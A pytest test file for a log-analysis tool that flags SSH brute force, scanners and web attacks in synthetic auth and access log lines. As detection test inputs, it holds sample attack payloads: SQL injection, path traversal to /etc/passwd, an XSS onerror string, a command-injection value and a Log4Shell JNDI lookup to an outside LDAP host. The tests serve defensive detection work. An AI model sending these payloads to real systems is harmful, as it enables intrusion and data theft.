import gzip
import json
from datetime import timedelta
from pathlib import Path

import pytest

from log_sentinel.cli import main
from log_sentinel.detectors import Config, detect
from log_sentinel.parsers import parse_line, parse_log

SAMPLES = Path(__file__).parent.parent / "samples"


def ssh(second, user="root", ip="203.0.113.5", ok=False, minute=0):
    verb = "Accepted" if ok else "Failed"
    when = f"Mar 14 02:{minute:02d}:{second:02d}"
    return f"{when} web sshd[1]: {verb} password for {user} from {ip} port 22 ssh2"


def web(target, status=200, ip="198.51.100.1", agent="Mozilla/5.0"):
    return f'{ip} - - [14/Mar/2026:09:00:00 +0000] "GET {target} HTTP/1.1" {status} 10 "-" "{agent}"'


def rules(lines, **config):
    return [a.rule for a in detect(parse_log(lines, 2026), Config(**config))]


def test_brute_force_is_reported_once():
    assert rules([ssh(s) for s in range(20)]) == ["SSH brute force"]


def test_slow_failures_stay_below_the_threshold():
    assert rules([ssh(0, minute=m * 6) for m in range(8)]) == []


def test_login_after_brute_force_is_critical():
    alerts = detect(parse_log([ssh(s) for s in range(6)] + [ssh(10, ok=True)], 2026))
    assert (alerts[0].rule, alerts[0].severity) == ("SSH login after brute force", "critical")


def test_one_typo_then_login_is_normal():
    assert rules([ssh(1), ssh(5, ok=True)]) == []


def test_login_long_after_the_failures_is_not_linked():
    lines = [ssh(s) for s in range(6)] + [ssh(0, ok=True, minute=30)]
    assert "SSH login after brute force" not in rules(lines)


def test_many_users():
    assert rules([ssh(i, user=u) for i, u in enumerate("abcd")]) == ["SSH attempts across many users"]


def test_username_cannot_spoof_the_source_address():
    event = parse_line(ssh(1, user="x from 192.0.2.1 port 1", ip="203.0.113.5"), 2026)
    assert event.source == "203.0.113.5"


@pytest.mark.parametrize("target, rule", [
    ("/?id=1%27%20OR%201=1--", "SQL injection attempt"),
    ("/?id=1+UNION+ALL+SELECT+1", "SQL injection attempt"),
    ("/?f=%252e%252e%252f%252e%252e%252fetc/passwd", "Path traversal attempt"),
    ("/?q=%3Cimg%20src=x%20onerror=alert(1)%3E", "Cross-site scripting attempt"),
    ("/?host=127.0.0.1;cat%20/x", "Command injection attempt"),
    ("/?x=${jndi:ldap://198.51.100.2/a}", "Log4Shell probe"),
])
def test_web_signatures(target, rule):
    assert rule in rules([web(target)])


@pytest.mark.parametrize("target", [
    "/search?q=union+square+hotels", "/blog/select-a-plan", "/docs/../index.html",
    "/?q=rock+and+roll", "/?title=O%27Reilly+or+Packt",
])
def test_benign_requests(target):
    assert rules([web(target)]) == []


def test_answered_payload_is_rated_higher():
    def severity(status):
        return detect(parse_log([web("/?q=%3Cscript%3E", status)]))[0].severity
    assert (severity(200), severity(403)) == ("high", "medium")


def test_content_discovery_and_scanner():
    found = rules([web(f"/{i}", 404, agent="gobuster/3.6") for i in range(15)])
    assert set(found) == {"Content discovery", "Known scanner user agent"}


def test_window_is_configurable():
    lines = [ssh(0, minute=m * 6) for m in range(8)]
    assert rules(lines, window=timedelta(hours=1)) == ["SSH brute force"]


def test_garbage_lines_are_skipped():
    bad = ["", "\x00\xff", "Feb 31 00:00:00 h sshd[1]: Failed password for a from 192.0.2.1 port 1", "{}"]
    assert list(parse_log(bad, 2026)) == []


def test_iso_timestamps():
    line = "2026-03-14T02:00:00.123456+00:00 web sshd[1]: Failed password for a from 192.0.2.1 port 1 ssh2"
    assert parse_line(line, 1999).time.year == 2026


def test_cli_on_the_sample_logs(capsys):
    logs = [str(SAMPLES / "auth.log"), str(SAMPLES / "access.log")]
    assert main([*logs, "--json", "--year", "2026", "--fail-on", "critical"]) == 1
    alerts = json.loads(capsys.readouterr().out)
    assert alerts[0]["technique"] == "T1078"
    assert "192.0.2.10" not in {a["source"] for a in alerts}


def test_cli_gzip_and_missing_file(tmp_path, capsys):
    path = tmp_path / "auth.log.gz"
    path.write_bytes(gzip.compress("\n".join(ssh(s) for s in range(6)).encode()))
    assert main([str(path)]) == 0
    assert "SSH brute force" in capsys.readouterr().out
    assert main([str(tmp_path / "missing.log")]) == 2
